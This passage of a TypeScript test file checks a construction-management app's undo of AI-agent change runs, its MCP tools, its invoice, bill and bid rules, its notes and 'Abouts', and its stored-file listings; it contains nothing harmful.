    rowsOf(db0, putJob(db0, { ...job, address: 'earlier' }), 'early', -40),
    rowsOf(db0, s1, 'r1', 0),
    rowsOf(s1, putJob(s1, { ...job, address: 'cli' }), 'cli-1', 5, cli),
    rowsOf(s1, s2, 'r2', 10),
    rowsOf(s2, putJob(s2, { ...job, notes: 'app' }), 'app-1', 15, person),
    rowsOf(s2, s3, 'r3', 20),
    rowsOf(s3, putJob(s3, { ...job, address: 'later' }), 'late', 60),
  ];
  const runRows = newestFirst([timeline[1], timeline[3], timeline[5]].flat());
  const all = newestFirst(timeline.flat());
  const whole = groupRuns(groupChanges(all, db0)).find((r) => r.changes.some((c) => c.id === 'r2'))!;
  check(whole.changes.map((c) => c.id).join() === 'r3,r2,r1', '(the run is r3, r2, r1 among the other changes)');
  const read = await readRun(sourceOf(all), whole.id, db0);
  check(JSON.stringify(read.map((e) => e.seq)) === JSON.stringify(runRows.map((e) => e.seq)), 'readRun reads exactly the run: none of the earlier or later run, the CLI or the person');
  // the run cut by a page boundary: the first page holds r3 only, the second the rest
  const page1 = all.filter((e) => e.seq >= Math.min(...runRows.filter((x) => x.changeId === 'r3').map((x) => x.seq)));
  const page2 = all.filter((e) => !page1.includes(e));
  const cut = groupRuns(groupChanges(page1, db0)).find((r) => r.via.kind === 'agent' && r.changes[0].id === 'r3')!;
  const fromCut = groupRuns(groupChanges(await readRun(sourceOf(all), cut.id, db0), db0))[0];
  const older = groupRuns(groupChanges(page2, db0)).find((r) => r.changes.some((c) => c.id === 'r1'))!;
  const both = groupRuns(groupChanges([...page1, ...page2], db0)).find((r) => r.changes.some((c) => c.id === 'r1'))!;
  check(fromCut.id === whole.id && older.id === whole.id && both.id === whole.id && cut.id !== whole.id, 'the run id is the same whether the run arrives in one page or across two (and readRun from the part on the first page finds the whole run and its id)');
  // a long run: readRun pages back and forward
  let longDb = db0;
  const longRows: ResolvedEntry[] = [];
  for (let i = 0; i < 300; i++) {
    const next = putPerson(longDb, buildPerson({ firstName: `Step ${i}` }));
    longRows.push(...rowsOf(longDb, next, `long-${i}`, 100 + i));
    longDb = next;
  }
  const longAll = newestFirst(longRows);
  const firstPage = groupRuns(groupChanges(longAll.slice(0, 50), longDb))[0];
  asked.length = 0;
  const longRead = await readRun(sourceOf(longAll), firstPage.id, longDb);
  check(longRead.length === 300 && groupRuns(groupChanges(longRead, longDb))[0].id === runId('claude', 'u-dana', 'long-0') && asked.filter((f) => f.before !== undefined).length >= 2, `readRun reads a run of 300 changes from its newest 50, a page at a time (${asked.length} reads)`);
  check((await readRun(sourceOf(all), runId('cli-laptop', 'u-dana', 'r2'), db0)).length === 0 && (await readRun(sourceOf(all), runId('claude', 'u-dana', 'nope'), db0)).length === 0, 'an id whose change is another connection\'s, or no change, reads nothing');

  // undoing it
  const changes = changesToUndo(runRows, s3);
  check(changes.map((c) => c.id).join() === 'r3,r2,r1', 'changesToUndo: the run\'s changes, newest first');
  const plan = planUndoRun(s3, changes, owner, { skipConflicts: false });
  check(!plan.refused && !plan.conflicts.length && plan.restored.length === 2 && norm(plan.next) === norm(db0), 'undoing a run of three changes restores all three, newest first, and the data equals the state before the run');
  check(planUndoRun(plan.next, changes, owner, { skipConflicts: false }).restored.length === 0, 'undoing it again restores nothing');
  const run = groupRuns(groupChanges(runRows, s3))[0];
  check(/^Undo: Claude's run for Dana Cole, 3 changes, Nov 28, \d+:\d\d [AP]M–\d+:\d\d [AP]M UTC$/.test(runUndoDescription(run, 'UTC')), `saved as one change: "${runUndoDescription(run, 'UTC')}"`);
  const net = changeToUndo(runRows, s3)!;
  check(JSON.stringify(runSummary(net, plan)) === JSON.stringify({ restores: ['Removes person Sam Glazier', `Puts job ${job.name} back as it was`], leaves: [] }), 'the summary names what goes back across the run, as the run left it');

  // a conflict in the middle change: that record is left alone, and with skipConflicts the others go back
  const later = putJob(s3, { ...s3.jobs.find((j) => j.id === job.id)!, name: 'Renamed since' });
  const blocked = planUndoRun(later, changes, owner, { skipConflicts: false });
  check(blocked.next === later && !blocked.restored.length && blocked.conflicts.map((c) => c.key.id).join() === job.id, 'a conflict in the middle change stops the run undo and lists that record');
  const rest = planUndoRun(later, changes, owner, { skipConflicts: true });
  check(rest.next.jobs.find((j) => j.id === job.id)!.name === 'Renamed since' && !rest.next.people.some((p) => p.id === contact.id) && rest.restored.every((k) => k.id !== job.id), 'with skipConflicts the record in conflict keeps its later edit and the rest of the run is undone');
  // someone edits the person between Claude's two changes to it: it is left alone in both, not half undone
  const s2b = putPerson(s2, { ...contact, email: 'sam@glass.example' });
  const s3b = putPerson(s2b, { ...contact, email: 'sam@glass.example', phone: '555-0199' });
  const between = changesToUndo(newestFirst([...rowsOf(db0, s1, 'b1', 0), ...rowsOf(s1, s2, 'b2', 10), ...rowsOf(s2b, s3b, 'b3', 20)]), s3b);
  const half = planUndoRun(s3b, between, owner, { skipConflicts: true });
  check(half.conflicts.some((c) => c.key.id === contact.id) && !half.restored.some((k) => k.id === contact.id) && JSON.stringify(half.next.people.find((p) => p.id === contact.id)) === JSON.stringify(s3b.people.find((p) => p.id === contact.id)) && half.next.jobs.find((j) => j.id === job.id)!.name === job.name, 'a record changed by someone between two of the run\'s changes is left alone in both; the rest goes back');

  // a rule that refuses one change refuses the whole run, and nothing changes
  const sentBudget = db0.budgets.find((b) => b.status === 'Sent' && b.kind === 'Proposal')!;
  const approved = approveBudget(db0, sentBudget.id, { signedBy: 'Pat', date: '2026-11-28', declineIds: [] });
  const renamed = putJob(approved, { ...approved.jobs.find((j) => j.id === job.id)!, name: 'Renamed after approving' });
  const moneyRun = changesToUndo(newestFirst([...rowsOf(db0, approved, 'm1', 0), ...rowsOf(approved, renamed, 'm2', 5)]), renamed);
  const billed = createInvoice(renamed, sentBudget.jobId, sentBudget.partyId);
  const refused = planUndoRun(billed, moneyRun, owner, { skipConflicts: true });
  check(refused.refused.includes('is billed on Invoice') && refused.refused.startsWith("Can't undo \"") && refused.next === billed && !refused.restored.length, `a rule refusal in one change refuses the run, and the job rename is not undone either ("${refused.refused}")`);

  // who may undo a run
  const sam: UndoActor = { memberId: db0.team[1].id, accountId: 'u-sam', admin: false };
  check(planUndoRun(s3, changes, sam, { skipConflicts: true }).refused.includes('Only the person who made a change') && planUndoRun(s3, changes, sam, { skipConflicts: true }).next === s3, "a member is refused another member's agent's run");
  check(!planUndoRun(s3, changes, owner, { skipConflicts: true }).refused && !planUndoRun(s3, changes, { accountId: 'u-dana', admin: false }, { skipConflicts: true }).refused, 'an admin may undo it, and so may the member the agent worked for');

  // a long run's summary counts records by kind
  const manyNet = changeToUndo(longRows, longDb)!;
  const manyPlan = planUndoRun(longDb, changesToUndo(longRows, longDb), owner, { skipConflicts: true });
  check(JSON.stringify(runSummary(manyNet, manyPlan).restores) === JSON.stringify(['Removes 300 people']) && norm(manyPlan.next) === norm(db0), 'a long run is summed up by kind ("Removes 300 people") and undone whole');

  // timing: groupRuns on 5,000 changes
  const vias = [claude, cli, person, { kind: 'agent', clientId: 'other', name: 'Other' } as Via];
  // four connections taking turns, a change every 5 minutes, with an hour's pause after every 50
  const big = Array.from({ length: 5000 }, (_, i) => change(`g${i}`, -(i * 5 + Math.floor(i / 50) * 60), vias[i % 4]));
  const t0 = performance.now();
  const bigRuns = groupRuns(big);
  const ms = performance.now() - t0;
  check(bigRuns.length > 0 && ms < 50, `groupRuns on 5,000 changes: ${ms.toFixed(1)} ms, ${bigRuns.length} runs (bar 50 ms)`);
}

// ── undo_run and recent_changes' run ids, through a real MCP client ──────────────────────────
{
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  fake.by = 'u-dana';
  const c = await connect(st);
  const before = st.db;
  const job = before.jobs[2];
  fake.clientId = 'claude';
  const made = await call(c, 'create_job', { name: 'Call the glazier' });
  await call(c, 'update_job', { jobId: job.id, name: 'Renamed by Claude' });
  await call(c, 'update_job', { jobId: made.data.id, status: 'Estimating' });
  fake.clientId = null;
  await call(c, 'update_job', { jobId: before.jobs[3].id, notes: 'Dana in the app' });
  type Out = { id: string; via: string; run?: string; description: string };
  const recent = ((await call(c, 'recent_changes', { limit: 5 })).data?.changes ?? []) as Out[];
  const agents = recent.filter((x) => x.via === 'agent');
  check(agents.length === 3 && agents.every((x) => x.run && x.run === agents[0].run) && !recent.find((x) => x.via === 'person')?.run, `recent_changes gives each agent change its run id, the same for all three, and none to a person's change (${agents[0]?.run})`);
  const paged = ((await call(c, 'recent_changes', { limit: 1, via: 'agent', before: fake.history.filter((h) => h.change_id === agents[0].id).at(-1)!.seq })).data?.changes ?? []) as Out[];
  check(paged[0]?.run === agents[0].run, 'the same run id on a later page');
  const runId = agents[0].run!;
  const askedFirst = await call(c, 'undo_run', { runId });
  check(askedFirst.data?.needsConfirmation && askedFirst.data.change.startsWith('Undo this run: Claude for Dana Cole') && askedFirst.data.change.includes('3 changes') && askedFirst.data.change.includes('Removes job Call the glazier') && st.db.jobs.length === before.jobs.length + 1, `undo_run asks first, stating the run and what goes back ("${askedFirst.data?.change}")`);
  fake.clientId = 'claude';
  const done = await call(c, 'undo_run', { runId, confirmed: true });
  fake.clientId = null;
  const now = st.db;
  check(done.data?.changes === 3 && done.data.description.startsWith("Undo: Claude's run for Dana Cole, 3 changes, ") && now.jobs.length === before.jobs.length && now.jobs.find((j) => j.id === job.id)!.name === job.name, 'undo_run with confirmation undoes all three: the new job is gone and the other job has its name back');
  const undoRows = fake.history.filter((h) => h.description === done.data?.description);
  check(undoRows.length > 0 && new Set(undoRows.map((h) => h.change_id)).size === 1 && undoRows.every((h) => h.context?.tool === 'undo_run'), 'the run undo is one change in history, by undo_run');
  check((await call(c, 'undo_run', { runId, confirmed: true })).error.includes('Nothing to undo') && fake.history.filter((h) => h.description?.startsWith("Undo: Claude's run")).length === undoRows.length, 'undoing the run again (its undo joined it, made through the same connection) has nothing left to undo and saves nothing');
  check((await call(c, 'undo_run', { runId: 'nope' })).error.includes('No agent run'), 'undo_run on an unknown id says where run ids come from');
  const sam = await connect(st, { user: { email: 'sam@example.com', name: 'Sam' } });
  check((await call(sam, 'undo_run', { runId })).error.includes('Only the person who made a change'), "undo_run refuses someone else's run before anyone is asked");
  const askedInForm: string[] = [];
  const form = await connect(st, { modern: true, elicit: 'decline', asked: askedInForm });
  fake.clientId = 'claude';
  const again = await call(c, 'create_job', { name: 'Second try' });
  fake.clientId = null;
  const run2 = (((await call(c, 'recent_changes', { limit: 1, via: 'agent' })).data?.changes ?? []) as Out[])[0].run!;
  const declined = await call(form, 'undo_run', { runId: run2 });
  check(askedInForm[0]?.startsWith('Undo this run: ') && declined.data?.changed === false && st.db.jobs.some((j) => j.id === again.data.id), 'undo_run asks in a form where the client has one; declining changes nothing');
}

// ── One rule each: the app and agents refuse the same things, in the same words ─────────────
{
  const st: Store = { db: { ...store.db, plugins: undefined } };
  const c = await connect(st);
  const refusal = async (name: string, args: Record<string, unknown>) => (await call(c, name, { ...args, confirmed: true })).error;
  const job = st.db.jobs.find((j) => billableBudgets(st.db, j.id).length)!;
  const code = st.db.costCodes[0].id;

  // an invoice billing nothing can't be sent, in the app's status menu or by an agent
  const inv = (await call(c, 'create_invoice', { jobId: job.id })).data;
  const why = whyNotInvoiceStatus(st.db, inv.id, 'Sent');
  check(why.includes('bills nothing') && setInvoiceStatus(st.db, inv.id, 'Sent') === st.db, 'the app won\'t send an invoice that bills nothing');
  check((await refusal('set_invoice_status', { invoiceId: inv.id, status: 'Sent' })) === why, 'set_invoice_status refuses it with the same reason');
  check((await refusal('record_payment', { invoiceId: inv.id, amount: 10, date: '2026-11-27', method: 'Check' })) === whyNotPayInvoice(st.db, inv.id, 10), 'record_payment on a draft gives the app\'s reason');
  const noJob = st.db.jobs.find((j) => !billableBudgets(st.db, j.id).length)!;
  check((await refusal('create_invoice', { jobId: noJob.id })) === whyNotCreateInvoice(st.db, noJob.id) && createInvoice(st.db, noJob.id, '') === st.db, 'an invoice needs an approved budget, in the app and for agents');

  // a bill for nothing can't be approved to pay
  const vendor = st.db.accounts.find((a) => a.types.includes('Subcontractor'))!;
  const bill = (await call(c, 'create_bill', { jobId: job.id, vendorId: vendor.id, lines: [{ description: 'TBD', costCodeId: code, amount: 0 }] })).data;
  const b = st.db.bills.find((x) => x.id === bill.id)!;
  check(!canMoveBill(st.db, b, 'Open') && setBillStatus(st.db, b.id, 'Open') === st.db, "the app's status menu won't approve a bill for nothing");
  check((await refusal('set_bill_status', { billId: b.id, status: 'Open' })) === whyNotMoveBill(st.db, b, 'Open'), 'set_bill_status refuses it with the same reason');

  // budgets and bids
  const draft = st.db.budgets.find((x) => x.status === 'Draft')!;
  check((await refusal('approve_budget', { budgetId: draft.id, signedBy: 'X', date: '2026-11-27' })) === whyNotBudgetStatus(st.db, draft.id, 'Approved'), 'approve_budget on a draft gives the app\'s reason');
  const unpriced = st.db.bids.find((x) => !(x.amount > 0) && x.status !== 'Awarded')!;
  check((await refusal('award_bid', { bidId: unpriced.id })) === whyNotAward(st.db, unpriced.id) && awardBid(st.db, unpriced.id, true) === st.db, 'award_bid on an unpriced bid gives the app\'s reason');
  check((await refusal('record_bid', { bidId: unpriced.id, amount: 0 })) === whyNotRecordBid(st.db, unpriced.id, { amount: 0, itemPrices: {} }), 'record_bid with no price gives the app\'s reason');

  // jobs and contacts: the forms' rules
  const other = st.db.jobs[1];
  check((await call(c, 'update_job', { jobId: st.db.jobs[0].id, name: other.name.toUpperCase() })).error === whyNotJobName(st.db, other.name, st.db.jobs[0].id), "update_job won't give a job another job's name");
  const link = st.db.jobLinks[0];
  check((await call(c, 'link_to_job', { jobId: link.jobId, partyId: link.partyId, role: link.role.toLowerCase() })).error === 'They already have this role on the job.', 'link_to_job treats roles case-insensitively, as the form does');
  const p = st.db.people.find((x) => x.email)!;
  check(!(await call(c, 'create_person', { firstName: 'Second', lastName: 'Spouse', email: p.email })).error, 'create_person allows a shared email, as the form does');

  // the builders
  const built = buildJob({ name: '  Elm Street  ' });
  check(built.name === 'Elm Street' && built.start === todayYmd() && built.end === built.start && built.status === 'Lead', 'buildJob tidies the name and dates a new job today (local time)');
  const undated = { ...built, start: '', end: '' };
  check(buildJob({ name: 'Elm Annex' }, undated).end === '' && buildJob({ name: 'Elm Annex' }, undated).start === '', 'renaming preserves blank job dates');
  check(buildJob({ end: '2027-01-31' }, built).start === built.start && buildJob({ end: '2027-01-31' }, built).id === built.id, 'buildJob changes an existing job in place');
  const linked = setJobCustomer(putJob(st.db, built), built.id, p.id);
  check(linked.jobLinks.some((l) => l.jobId === built.id && l.partyId === p.id && l.role === 'Customer') && setJobCustomer(linked, built.id, '', p.id).jobLinks.every((l) => l.jobId !== built.id), 'setJobCustomer adds and swaps the customer');
  const acct = buildAccount(st.db, { name: ' Glass Co ', types: ['Supplier'], trade: ' ' });
  const joined = putPerson(putAccount(st.db, acct), buildPerson({ firstName: 'Ann' }), { accountId: acct.id, title: ' Owner ' });
  check(acct.name === 'Glass Co' && acct.trade === undefined && joined.memberships.some((m) => m.accountId === acct.id && m.primary && m.title === 'Owner'), 'buildAccount and putPerson: the first person in an account is its main contact');
}

// ── Notes and Abouts: core's rules (src/core/notes/) on the sample data ────────────────────────
{
  const db = seed();
  const note = (about: RecordRef[], extra: Partial<NoteInput> = {}): NoteInput => ({ about, kind: 'call', date: '2026-11-27', author: 'u1', body: 'Called about it.', ...extra });
  const added = (d: Db) => d.notes[d.notes.length - 1];
  const has = (refs: RecordRef[], collection: string, id: string) => refs.some((r) => r.collection === collection && r.id === id);

  check(db.notes.length > 0 && db.notes.some((n) => n.byAgent && n.source) && db.notes.some((n) => n.decision?.status === 'decided') && db.abouts.length === 2, 'the sample data has a log, with a decision and an agent entry, and two Abouts');
  check(db.notes.every((n) => !whyNotNote(db, NOTABLE, n) && JSON.stringify(rollUp(db, NOTABLE, n.about)) === JSON.stringify(n.about)), 'every sample note passes the rules and is already rolled up');
  const own = readyDb({ companyName: 'Own Co.', jobs: [{ ...db.jobs[0], id: 'job-own' }] });
  check(own.notes.length === 0 && own.abouts.length === 0, "a company's own data gets two empty lists");

  const inv = db.invoices.find((i) => i.id === 'inv-j12-2')!;
  const onInvoice = putNote(db, NOTABLE, note([{ collection: 'invoices', id: inv.id }]));
  check(has(added(onInvoice).about, 'jobs', 'j12') && has(added(onInvoice).about, 'accounts', 'c1') && added(onInvoice).about.length === 3, 'a note on an invoice is also linked to its job and customer');
  const bid = (db as unknown as { bids: { id: string; packageId: string; jobId: string; vendorId: string }[] }).bids.find((b) => b.vendorId)!;
  const onBid = added(putNote(db, NOTABLE, note([{ collection: 'bids', id: bid.id }]))).about;
  check(has(onBid, 'bidPackages', bid.packageId) && has(onBid, 'jobs', bid.jobId) && has(onBid, 'accounts', bid.vendorId) && onBid.length === 4, 'a note on a bid is also linked to its package, job and vendor');

  const toLine = note([{ collection: 'budgetLines', id: db.budgetLines[0].id }]);
  check(whyNotNote(db, NOTABLE, toLine).includes('budgetLines') && putNote(db, NOTABLE, toLine) === db, 'a link to a budget line is refused with a reason');
  check(whyNotNote(db, NOTABLE, note([{ collection: 'jobs', id: 'no-such-job' }])) !== '', 'a link to a record that does not exist is refused');

  const job = buildJob({ name: 'Notes test job' });
  const withNote = putNote(putJob(db, job), NOTABLE, note([{ collection: 'jobs', id: job.id }, { collection: 'people', id: 'p1' }]));
  const n = added(withNote);
  const gone = { ...withNote, jobs: withNote.jobs.filter((j) => j.id !== job.id) };
  check(gone.notes.some((x) => x.id === n.id) && !has(liveLinks(gone, n), 'jobs', job.id) && has(liveLinks(gone, n), 'people', 'p1') && has(n.about, 'jobs', job.id), 'after a linked job is deleted, liveLinks omits it and the note keeps the link');
  check(editNote(gone, NOTABLE, n.id, { body: 'Called back.' }).notes.find((x) => x.id === n.id)?.body === 'Called back.', 'a note whose job was deleted can still be edited');
  check(notesAbout(withNote, { collection: 'jobs', id: job.id })[0]?.id === n.id && deleteNote(withNote, n.id).notes.length === db.notes.length, 'notesAbout finds it, and deleteNote removes it');

  const decided = note([{ collection: 'jobs', id: 'j8' }], { kind: 'decision', byAgent: true, decision: { status: 'decided', decidedBy: 'Sam Ortiz' } });
  check(whyNotDecide(decided, true) !== '' && putNote(db, NOTABLE, decided) === db, 'an agent cannot mark a decision decided without a source');
  check(putNote(db, NOTABLE, { ...decided, source: { kind: 'email', ref: 'm1' } }) !== db && putNote(db, NOTABLE, { ...decided, decision: { status: 'proposed' } }) !== db, 'it can with a source, or as proposed');

  const j12 = { collection: 'jobs', id: 'j12' };
  const v = db.abouts.find((a) => a.id === aboutId(j12))!.version;
  const saved = putAbout(db, NOTABLE, { about: j12, body: 'Framing done.', from: [], updatedBy: 'Dana Cole' }, v);
  check(saved.abouts.find((a) => a.id === aboutId(j12))?.version === v + 1, 'putAbout saves the next version');
  const stale = { about: j12, body: 'Older text.', from: [], updatedBy: "Dana Cole's agent", byAgent: true };
  check(whyNotAbout(saved, NOTABLE, j12, v) !== '' && putAbout(saved, NOTABLE, stale, v) === saved, 'putAbout with an old version is refused');
  check(whyNotAbout(db, NOTABLE, { collection: 'invoices', id: inv.id }, 0) !== '', 'an invoice takes no About');

  const runs = 200;
  const t0 = performance.now();
  for (let i = 0; i < runs; i++) seed();
  const lists = Object.values(db).filter(Array.isArray) as unknown[][];
  console.log(`  seed(): ${((performance.now() - t0) / runs).toFixed(3)} ms over ${runs} runs; sample data ${lists.reduce((s, l) => s + l.length, 0)} records, ${JSON.stringify(db).length} bytes`);
}

// ── The About (src/plugins/notes/About.tsx): two saves from one version, who it says updated it, its history ──
{
  const { aboutWriter } = await import('../src/core/notes/notes');
  const { describeEntry } = await import('../src/core/history/describe');
  const db = seed();
  const maya = { collection: 'people', id: 'p1' };
  const read = db.abouts.find((a) => a.id === aboutId(maya))?.version ?? 0;
  const first = putAbout(db, NOTABLE, { about: maya, body: 'Maya decides on finishes.', from: [], updatedBy: aboutWriter('Dana Cole') }, read);
  const second = { about: maya, body: 'Jon handles payments.', from: [], updatedBy: aboutWriter('Alex Chen') };
  const why = whyNotAbout(first, NOTABLE, maya, read);
  check(read === 0 && first.abouts.find((a) => a.id === aboutId(maya))?.body === 'Maya decides on finishes.', 'a first About is saved from version 0');
  check(why.includes(`read version ${read}, now version ${read + 1}`) && putAbout(first, NOTABLE, second, read) === first, 'a second save from the same version is refused, with the reason');
  check(aboutWriter('Dana Cole') === 'Dana Cole' && aboutWriter('Dana Cole', true) === "Dana Cole's agent", "an About says who updated it: the person, or the person's agent");
  const j12 = db.abouts.find((a) => a.id === 'jobs:j12')!;
  check(describeEntry({ collection: 'abouts', recordId: j12.id, op: 'update', before: j12, after: { ...j12, body: 'New.', version: 2 } }, db) === 'Updated the About for 2243 Lincoln - Remodel', "History names whose About changed");
}

// ── The Log (src/plugins/notes/): notes and activity in one timeline, its filters, and notes only on plugins that are on ──
{
  const { logOf } = await import('../src/plugins/notes/timeline');
  const { notableOf } = await import('../src/seed');
  const db = seed();
  const job = buildJob({ name: 'Log test job' });
  const ref = { collection: 'jobs', id: job.id };
  const ev = (id: string, date: string): Activity => ({ id, date, partyId: 'c1', jobId: job.id, title: '', doc: 'Bill 1', amount: 0, text: id, color: '' });
  const n = (id: string, date: string, created: string, extra: Partial<NoteInput> = {}) => ({ id, about: [ref], kind: 'call' as const, date, author: 'u1', body: id, created, updated: created, ...extra });
  const base = putJob(db, job);
  const d: Db = {
    ...base,
    activity: [...base.activity, ev('e-early', '2026-11-20T10:00:00'), ev('e-same', '2026-11-20T15:00:00'), ev('e-same-later', '2026-11-20T15:00:00')],
    notes: [
      ...base.notes,
      n('n-late', '2026-11-19', '2026-11-25T12:00:00'),
      n('n-same', '2026-11-20T15:00', '2026-11-21T09:00:00'),
      n('n-dec', '2026-11-21', '2026-11-21T10:00:00', { kind: 'decision', decision: { status: 'decided' } }),
      n('n-day-b', '2026-11-22', '2026-11-22T11:00:00'),
      n('n-day-a', '2026-11-22', '2026-11-22T08:00:00'),
    ],
  };
  const ids = (es: ReturnType<typeof logOf>) => es.map((e) => (e.type === 'note' ? e.note.id : e.activity.id)).join(' ');
  check(
    ids(logOf(d, ref)) === 'n-day-b n-day-a n-dec n-same e-same-later e-same e-early n-late',
    'the Log is newest first: notes with the same date by when written, a note before an event in the same second, events in the same second newest recorded first, a note written later about an earlier day placed on that day',
  );
  check(ids(logOf(d, ref, 'call')) === 'n-day-b n-day-a n-same n-late' && ids(logOf(d, ref, 'activity')) === 'e-same-later e-same e-early', 'the Log filters by kind of note, or to activity only');
  check(ids(logOf(d, ref, 'all', true)) === 'n-dec' && ids(logOf(d, ref, 'call', true)) === '', 'decisions only keeps only decisions, and no activity');
  check(logOf(d, { collection: 'accounts', id: 'c1' }).some((e) => e.type === 'activity' && e.activity.id === 'e-same'), "a company's Log has the activity events about it");

  const billsOff = notableOf(activeOf(PLUGIN_BASES, normalizeChoices({ off: ['buildtrack.bills'], roles: {} }))).map((x) => x.collection);
  check(billsOff.includes('bills') && billsOff.includes('bids') && billsOff.includes('jobs') && billsOff.includes('invoices'), "legacy choices preserve links to bills and bids");
  check(notableOf(PLUGIN_BASES).length === NOTABLE.length, 'with every plugin on, the notable list is NOTABLE');
}

// ── Stored files through fileUses/v1 and filesInUse, under the record that holds each ──
{
  const { setSignedCopy } = await import('../src/core/money-in/budgets');
  const { editBid, editPackage } = await import('../src/plugins/bids/bids');
  const usesFor = (plugins: PluginBase[], d: Db) => plugins.flatMap((p) => p.fileUses?.(d) ?? []);
  const file = (fileId: string, name: string, uploaded: string, type = 'application/pdf'): StoredFile => ({ fileId, name, type, size: 2048, uploaded });

  const sample = seed() as BidsDb;
  check(usesFor(PLUGIN_BASES, sample).length === 0, 'the sample data holds no files');

  const bill = sample.bills[0];
  const bid = sample.bids[0];
  const pkg = sample.bidPackages.find((p) => p.id === bid.packageId)!;
  const budget = sample.budgets.find((b) => b.status === 'Approved' || b.status === 'Sent')!;
  let d: BidsDb = editBill(sample, bill.id, () => ({ attachments: [file('f-bill', 'Lien release.pdf', '2026-11-20T09:00:00')] })) as BidsDb;
  d = editPackage(d, pkg.id, () => ({ attachments: [file('f-plans', 'Plans rev B.pdf', '2026-11-21T09:00:00'), file('f-photo', 'Site photo.jpg', '2026-11-22T09:00:00', 'image/jpeg')] }));
  d = editBid(d, bid.id, () => ({ attachments: [file('f-quote', 'Quote.pdf', '2026-11-23T09:00:00')] }));
  d = setSignedCopy(d, budget.id, file('f-signed', 'Signed proposal.pdf', '2026-11-24T09:00:00')) as BidsDb;

  // every StoredFile in the data, found by walking each record (not through the providers)
  const held: string[] = [];
  const walk = (v: unknown, at: string) => {
    if (Array.isArray(v)) v.forEach((x) => walk(x, at));
    else if (v && typeof v === 'object') {
      if (typeof (v as { fileId?: unknown }).fileId === 'string') held.push(`${at}|${(v as StoredFile).fileId}`);
      else Object.values(v).forEach((x) => walk(x, at));
    }
  };
  for (const [collection, list] of Object.entries(d)) if (Array.isArray(list)) list.forEach((r: { id: string }) => walk(r, `${collection}:${r.id}`));
  const uses = usesFor(PLUGIN_BASES, d);
  const listed = uses.map((u) => `${u.record.collection}:${u.record.id}|${u.file.fileId}`);
  check(held.length === 5 && listed.length === held.length && held.every((h) => listed.filter((x) => x === h).length === 1), `every stored file appears exactly once in fileUses, under the record that holds it (${listed.length} of ${held.length})`);
  const expected: Record<string, [string, string]> = {
    'f-bill': ['Bills', `/bills/${bill.id}`],
    'f-plans': ['Bid packages', `/bids/${pkg.id}`],
    'f-photo': ['Bid packages', `/bids/${pkg.id}`],
    'f-quote': ['Bids', `/bids/${pkg.id}`],
    'f-signed': ['Signed proposals and change orders', `/budgets/${budget.id}`],
  };
  check(uses.every((u) => expected[u.file.fileId]?.[0] === u.kind && expected[u.file.fileId]?.[1] === u.href), 'each file has its kind and the page of its record');
  check(uses.find((u) => u.file.fileId === 'f-bill')?.partyId === bill.vendorId && uses.find((u) => u.file.fileId === 'f-signed')?.jobId === budget.jobId, "a bill's file names its vendor, a signed copy its job");

  const inUse = [...CORE_AREAS, ...PLUGIN_BASES].flatMap((p) => p.filesInUse?.(d) ?? []);
  check(JSON.stringify([...new Set(uses.map((u) => u.file.fileId))].sort()) === JSON.stringify([...new Set(inUse)].sort()), 'the files listed are exactly the files kept (filesInUse)');

  const bidsOff = usesFor(activeOf(PLUGIN_BASES, normalizeChoices({ off: ['buildtrack.bids'], roles: {} })), d).map((u) => u.file.fileId).sort();
  check(JSON.stringify(bidsOff) === JSON.stringify(uses.map(u => u.file.fileId).sort()), 'legacy choices preserve bid files');
}

// ── Legacy Dropbox attachments remain readable in records ──
{
  const { isLinked } = await import('../src/data');
  const uploaded: StoredFile = { fileId: 'f-lien', name: 'Lien release.pdf', type: 'application/pdf', size: 2048, uploaded: '2026-11-20T09:00:00' };
  const legacyLinked: StoredFile = { fileId: 'dropbox:id:plans-b', name: 'A101 Plans rev B.pdf', type: 'application/pdf', size: 9_000_000, uploaded: '2026-11-18T15:00:00Z' };
  check(isLinked(legacyLinked.fileId) && !isLinked(uploaded.fileId), 'isLinked distinguishes legacy dropbox: ids from stored uploads');

  const sample = seed();
  const [bill] = sample.bills;
  const d = editBill(sample, bill.id, () => ({ attachments: [uploaded, legacyLinked] }));

  const agentStore: Store = { db: d };
  const agent = await connect(agentStore);
  const got = await call(agent, 'get_record', { collection: 'bills', id: bill.id });
  const atts = (got.data?.attachments ?? []) as StoredFile[];
  check(atts.some((a) => a.fileId === legacyLinked.fileId && a.name === legacyLinked.name), 'get_record keeps legacy attachments intact');
  await agent.close();
}

// ── Agents keep context (src/plugins/notes/tools.ts): brief, add_note, search_notes, update_about ──
{
  const { logOf } = await import('../src/plugins/notes/timeline');
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  const c = await connect(st);
  const dana = st.db.team[0];
  const j12 = { collection: 'jobs', id: 'j12' };
  const jobName = st.db.jobs.find((j) => j.id === 'j12')!.name;
  type Shaped = { id: string; type?: string; kind: string; by: string; byAgent?: boolean; body: string; decision?: { status: string }; about: { collection: string; id: string; label: string }[] };
  const has = (refs: { collection: string; id: string }[] | undefined, collection: string, id: string) => !!refs?.some((r) => r.collection === collection && r.id === id);

  check(st.db.abouts.length === 2 && st.db.abouts.every((a) => !whyNotAbout(st.db, NOTABLE, a.about, a.version, a.body)), 'the sample Abouts fit the length rule');

  // add_note: a source or who told it, written by an agent for the signed-in person
  const told = await call(c, 'add_note', { about: [j12], kind: 'call', body: 'Maya wants the hall oak floor refinished, not replaced.', toldBy: 'Maya Harper' });
  const toldNote = told.data?.note as Shaped;
  check(toldNote?.byAgent && toldNote.by === dana.name && toldNote.body.endsWith('\n\nTold to me by Maya Harper.'), 'add_note with toldBy: by an agent for Dana Cole, with who told it as the last line');
  check((await call(c, 'add_note', { about: [j12], kind: 'call', body: 'Heard the tile is late.' })).error.includes('source'), 'add_note without a source or toldBy is refused');
  const decided = { about: [j12], kind: 'decision', body: 'Maya approved the refinish price.', decision: { status: 'decided', decidedBy: 'Maya Harper' } };
  check((await call(c, 'add_note', { ...decided, toldBy: 'Jon Harper' })).error === whyNotDecide({ decision: { status: 'decided' } }, true), "an agent marking a decision decided without a source is refused, in core's words");
  const withSource = await call(c, 'add_note', { ...decided, source: { kind: 'email', ref: 'msg-123', label: 'Email from Maya Harper, Nov 28' } });
  check((withSource.data?.note as Shaped)?.decision?.status === 'decided', 'with a source quoting the person who decided, it is logged decided');
  const toLine = await call(c, 'add_note', { about: [{ collection: 'budgetLines', id: st.db.budgetLines[0].id }], kind: 'note', body: 'Owner questioned this line.', toldBy: 'Maya Harper' });
  check(toLine.error.startsWith("Notes can't be linked to budgetLines."), "a link to a budget line is refused with core's reason");
